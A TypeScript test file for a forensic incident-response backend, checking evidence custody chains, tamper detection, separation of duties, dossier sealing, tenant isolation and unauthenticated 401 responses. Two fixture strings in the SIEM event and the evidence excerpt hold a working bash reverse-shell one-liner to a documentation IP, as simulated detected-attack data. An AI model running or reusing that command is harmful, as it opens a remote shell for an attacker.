import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import express from 'express';

import {
  ForensicDomainError,
  ForensicStudioStoreService,
} from '../forensicStoreService.ts';
import {
  type ForensicSynthesisResult,
  verifyCustodyChain,
} from '../forensicService.ts';
import { processSiemIngestionBatch } from '../siemService.ts';
import { socStoreService } from '../socStoreService.ts';
import { v1Router } from '../v1Router.ts';

function makeTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test('Portal 2 Forensic Backend: WORM evidence acquisition, custody ledger, timeline reconstruction, separation of duties, dossier sealing, and tenant isolation', async () => {
  const tmpDir = makeTempDir('gs-forensic-');
  const tenantA = 'tenant-bd-forensic-a';
  const tenantB = 'tenant-bd-forensic-b';

  try {
    const store = new ForensicStudioStoreService(tmpDir);

    // Prepare a linked SIEM incident in socStoreService to verify timeline enrichment
    const conn = await socStoreService.registerConnector({
      tenantId: tenantA,
      name: 'Forensic Test Linux Connector',
      connectorType: 'linux_audit',
      authMode: 'MTLS_CERT',
      retryPolicy: 'EXPONENTIAL_BACKOFF',
      rateLimitPerMin: 500,
      otPassiveEnforced: false,
      provenance: 'REAL',
      actorUid: 'uid-lead-inv',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-for-conn-1',
    });

    const siemProc = processSiemIngestionBatch(
      {
        tenantId: tenantA,
        connectorId: conn.id,
        connectorType: 'linux_audit',
        otPassiveEnforced: false,
        rateLimitPerMin: 500,
        provenance: 'REAL',
        events: [
          {
            sourceEventId: 'for-evt-1',
            category: 'PROCESS_ACTIVITY',
            severity: 'CRITICAL',
            sourceHost: 'cbs-node-01',
            targetAsset: 'core-banking.gov.bd',
            actorLabel: 'www-data',
            action: 'process.exec',
            outcome: 'SUCCESS',
            summary: 'bash -i >& /dev/tcp/198.51.100.77/4444 0>&1 reverse shell',
          },
        ],
      },
      'uid-analyst-1',
      'GS-for-ing-1',
    );
    assert.equal(siemProc.ok, true);
    if (!siemProc.ok) throw new Error('Expected SIEM batch ok');
    await socStoreService.commitIngestedBatch({
      batch: siemProc.result,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
    });
    const siemAlerts = socStoreService.listAlerts({ tenantId: tenantA });
    assert.ok(siemAlerts.length >= 1);
    const promoted = await socStoreService.promoteAlertToIncident({
      tenantId: tenantA,
      alertId: siemAlerts[0].id,
      priority: 'P1',
      analystNotes: 'Escalating for forensic preservation',
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
      correlationId: 'GS-for-inc-1',
    });

    // 1. Create forensic case -> records initial CASE_OPENED timeline entry
    const forensicCase = await store.createCase({
      tenantId: tenantA,
      caseCode: 'CASE-BD-2026-009',
      titleEn: 'Core Banking Webshell Intrusion',
      titleBn: 'কোর ব্যাংকিং ওয়েবশেল অনুপ্রবেশ',
      classificationTier: 'CONFIDENTIAL',
      severity: 'CRITICAL',
      linkedIncidentId: promoted.incident.id,
      summary: 'Preserving volatile web worker telemetry and rootfs diff.',
      provenance: 'REAL',
      actorUid: 'uid-lead-inv',
    });
    assert.equal(forensicCase.status, 'OPEN');

    // 2. Acquire evidence -> WORM COMPLIANCE archival + initial COLLECTED custody + status COLLECTING
    const acq = await store.acquireEvidence({
      tenantId: tenantA,
      caseId: forensicCase.id,
      evidenceCode: 'EV-MEM-001',
      label: 'Web worker volatile process memory',
      artifactType: 'MEMORY_DUMP',
      acquisitionMethod: 'LiME volatile RAM capture',
      sourceHost: 'cbs-node-01',
      excerpt: 'bash -i >& /dev/tcp/198.51.100.77/4444 0>&1 detected in PID 4182',
      rawArtifactPayload: 'RAW_MEMORY_SLICE_SHA_VERIFIED',
      classificationTier: 'CONFIDENTIAL',
      actorUid: 'uid-lead-inv',
      actorRole: 'FORENSIC_INVESTIGATOR',
    });
    assert.equal(acq.wormVerification.verified, true);
    assert.equal(acq.initialCustody.sequence, 1);
    assert.equal(acq.initialCustody.action, 'COLLECTED');
    assert.match(acq.manifest.manifestSha256, /^[0-9a-f]{64}$/);
    const afterAcqCase = store.listCases(tenantA).find((c) => c.id === forensicCase.id)!;
    assert.equal(afterAcqCase.status, 'COLLECTING');
    assert.equal(afterAcqCase.evidenceCount, 1);

    // 3. Append second custody transfer & verify intact chain
    const cust2 = await store.appendCustody({
      tenantId: tenantA,
      caseId: forensicCase.id,
      evidenceId: acq.manifest.id,
      action: 'HASH_VERIFIED',
      fromCustodian: 'GovShield Sovereign WORM Vault',
      toCustodian: 'CIRT Forensic Lab Sandbox',
      locationRef: acq.manifest.storageRef,
      notes: 'Verified SHA-256 digest before memory timeline extraction.',
      actorUid: 'uid-analyst-2',
      actorRole: 'FORENSIC_INVESTIGATOR',
    });
    assert.equal(cust2.sequence, 2);
    assert.equal(cust2.prevCustodyHash, acq.initialCustody.custodyHash);

    const verifyOk = store.verifyCaseCustody(tenantA, forensicCase.id);
    assert.equal(verifyOk.status, 'VERIFIED');
    assert.equal(verifyOk.checkedCount, 2);

    // Verify tamper detection works when custody payload is altered
    const custodyEvents = store.listCustody(tenantA, forensicCase.id);
    const tamperedVerify = verifyCustodyChain({
      tenantId: tenantA,
      caseId: forensicCase.id,
      events: custodyEvents.map((ev, idx) =>
        idx === 1 ? { ...ev, notes: 'TAMPERED_CUSTODY_NOTES' } : ev,
      ),
    });
    assert.equal(tamperedVerify.status, 'TAMPER_DETECTED');
    assert.ok(tamperedVerify.brokenSequences.length >= 1);

    // 4. Timeline reconstruction includes CASE_OPENED, EVIDENCE_ACQUISITION, CUSTODY_EVENT, SIEM_ALERT & manual note
    await store.addTimelineAnnotation({
      tenantId: tenantA,
      caseId: forensicCase.id,
      occurredAtIso: '2026-12-12T11:45:00Z',
      sourceType: 'INVESTIGATOR_NOTE',
      summary: 'Confirmed malicious PHP dropper timestamp correlates with SIEM alert.',
      linkedEvidenceId: acq.manifest.id,
      artifactRef: acq.manifest.storageRef,
      actorUid: 'uid-lead-inv',
    });
    const timeline = store.listTimeline(tenantA, forensicCase.id);
    assert.ok(timeline.some((t) => t.sourceType === 'CASE_OPENED'));
    assert.ok(timeline.some((t) => t.sourceType === 'EVIDENCE_ACQUISITION'));
    assert.ok(timeline.some((t) => t.sourceType === 'CUSTODY_EVENT'));
    assert.ok(timeline.some((t) => t.sourceType === 'SIEM_ALERT'));
    assert.ok(timeline.some((t) => t.sourceType === 'INVESTIGATOR_NOTE'));

    // 5. Separation of duties on synthesis review and case sign-off
    const mockSynthesis: ForensicSynthesisResult = {
      provenance: 'REAL',
      caseId: forensicCase.id,
      classificationTier: 'CONFIDENTIAL',
      citedEvidenceIds: [acq.manifest.id],
      verifiedFacts: [`[${acq.manifest.id}] Reverse shell execution observed on cbs-node-01.`],
      aiHypotheses: ['Initial foothold likely via uploaded webshell script.'],
      unknownsAndGaps: ['Upstream proxy logs awaiting collection.'],
      recommendedNextSteps: ['Rotate compromised service account credentials.'],
      mitreTechniques: ['T1059.004'],
      executiveSummaryEn: 'Volatile capture confirms active bash reverse shell.',
      executiveSummaryBn: 'মেমোরি ক্যাপচারে সক্রিয় রিভার্স শেল নিশ্চিত হয়েছে।',
      hallucinatedCitationsStripped: 0,
      aiGovernance: {
        classificationTier: 'CONFIDENTIAL',
        redactedEntitiesCount: 1,
        inputSha256: crypto.createHash('sha256').update('in').digest('hex'),
        outputSha256: crypto.createHash('sha256').update('out').digest('hex'),
        modelId: 'gemini-4-hydrogen',
        promptVersion: 'v5.0-phase5-cited-forensics',
        requiresHumanSignOff: true,
      },
    };

    const persistedSynth = await store.persistGeneratedSynthesis({
      tenantId: tenantA,
      caseId: forensicCase.id,
      synthesis: mockSynthesis,
      actorUid: 'uid-lead-inv',
    });
    assert.ok(persistedSynth);

    await assert.rejects(
      () =>
        store.reviewSynthesis({
          tenantId: tenantA,
          synthesisId: persistedSynth.id,
          decision: 'APPROVED',
          reviewNotes: 'Self approval attempt must be blocked.',
          actorUid: 'uid-lead-inv',
          isPlatformAdmin: false,
        }),
      (err) => err instanceof ForensicDomainError && err.statusCode === 403,
    );

    const reviewedSynth = await store.reviewSynthesis({
      tenantId: tenantA,
      synthesisId: persistedSynth.id,
      decision: 'APPROVED',
      reviewNotes: 'Independent peer review verified evidence citations.',
      actorUid: 'uid-reviewer-3',
      isPlatformAdmin: false,
    });
    assert.equal(reviewedSynth.reviewStatus, 'APPROVED');

    const pendingCase = await store.submitForSignOff({
      tenantId: tenantA,
      caseId: forensicCase.id,
      actorUid: 'uid-lead-inv',
    });
    assert.equal(pendingCase.status, 'PENDING_SIGNOFF');

    // Creator cannot self-sign-off unless Platform Super Admin
    await assert.rejects(
      () =>
        store.signOffCase({
          tenantId: tenantA,
          caseId: forensicCase.id,
          decision: 'APPROVED',
          signOffNotes: 'Attempting self sign-off on case.',
          actorUid: 'uid-lead-inv',
          isPlatformAdmin: false,
        }),
      (err) => err instanceof ForensicDomainError && err.statusCode === 403,
    );

    const signedOff = await store.signOffCase({
      tenantId: tenantA,
      caseId: forensicCase.id,
      decision: 'APPROVED',
      signOffNotes: 'Independent CIRT Director sign-off granted for court dossier seal.',
      actorUid: 'uid-cirt-director',
      isPlatformAdmin: false,
    });
    assert.equal(signedOff.status, 'SIGNED_OFF');

    // 6. Seal and archive WORM court dossier + verify digest + enforce SEALED freeze
    const sealedExport = await store.sealAndArchiveExportDossier({
      tenantId: tenantA,
      caseId: forensicCase.id,
      actorUid: 'uid-cirt-director',
      isPlatformAdmin: false,
      correlationId: 'GS-for-seal-1',
    });
    assert.equal(sealedExport.wormVerification.verified, true);
    assert.equal(
      sealedExport.exportPackage.packageDigestSha256,
      sealedExport.dossierRecord.dossierSha256,
    );

    const dossierCheck = await store.verifyExportDossierWorm(tenantA, sealedExport.dossierRecord.dossierId);
    assert.equal(dossierCheck.wormVerification.verified, true);
    assert.equal(dossierCheck.canonicalDigestMatch, true);

    const sealedCase = store.listCases(tenantA).find((c) => c.id === forensicCase.id)!;
    assert.equal(sealedCase.status, 'SEALED');

    // Case freeze: further evidence acquisition must be rejected with 409
    await assert.rejects(
      () =>
        store.acquireEvidence({
          tenantId: tenantA,
          caseId: forensicCase.id,
          evidenceCode: 'EV-LATE-002',
          label: 'Post-seal evidence attempt',
          artifactType: 'LOG_BUNDLE',
          acquisitionMethod: 'syslog copy',
          sourceHost: 'cbs-node-01',
          excerpt: 'Should not be accepted after case is sealed.',
          classificationTier: 'OFFICIAL',
          actorUid: 'uid-lead-inv',
          actorRole: 'FORENSIC_INVESTIGATOR',
        }),
      (err) => err instanceof ForensicDomainError && err.statusCode === 409,
    );

    // 7. Cross-tenant boundary enforcement
    assert.equal(store.listCases(tenantB).length, 0);
    assert.throws(
      () => store.listEvidence(tenantB, forensicCase.id),
      (err) => err instanceof ForensicDomainError && err.statusCode === 404,
    );
    await assert.rejects(
      () => store.verifyExportDossierWorm(tenantB, sealedExport.dossierRecord.dossierId),
      (err) => err instanceof ForensicDomainError && err.statusCode === 404,
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Portal 2 API Security Gate: /api/v1/forensics/* endpoints fail closed with 401 RFC9457 when unauthenticated', async () => {
  const app = express();
  app.use(express.json());
  app.use('/api/v1', v1Router);

  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));

  try {
    const addr = server.address();
    assert.ok(addr && typeof addr === 'object');
    const base = `http://127.0.0.1:${addr.port}/api/v1`;

    for (const [method, endpoint] of [
      ['GET', '/forensics/cases?tenantId=tenant-bd-sovereign-pilot'],
      ['POST', '/forensics/cases'],
      ['GET', '/forensics/cases/case-1/evidence?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/forensics/cases/case-1/custody?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/forensics/cases/case-1/timeline?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/forensics/cases/case-1/dossiers?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/forensics/dossiers/dos-1/verify?tenantId=tenant-bd-sovereign-pilot'],
      ['POST', '/forensics/cases/case-1/seal-export'],
    ] as const) {
      const res = await fetch(`${base}${endpoint}`, {
        method,
        headers: { 'Content-Type': 'application/json' },
        body: method === 'POST' ? JSON.stringify({ tenantId: 'tenant-bd-sovereign-pilot' }) : undefined,
      });
      assert.equal(res.status, 401, `Expected 401 for ${method} ${endpoint}, got ${res.status}`);
      const problem = (await res.json()) as { type: string; status: number; correlation_id: string };
      assert.equal(problem.status, 401);
      assert.ok(problem.correlation_id.startsWith('GS-'));
    }
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
});
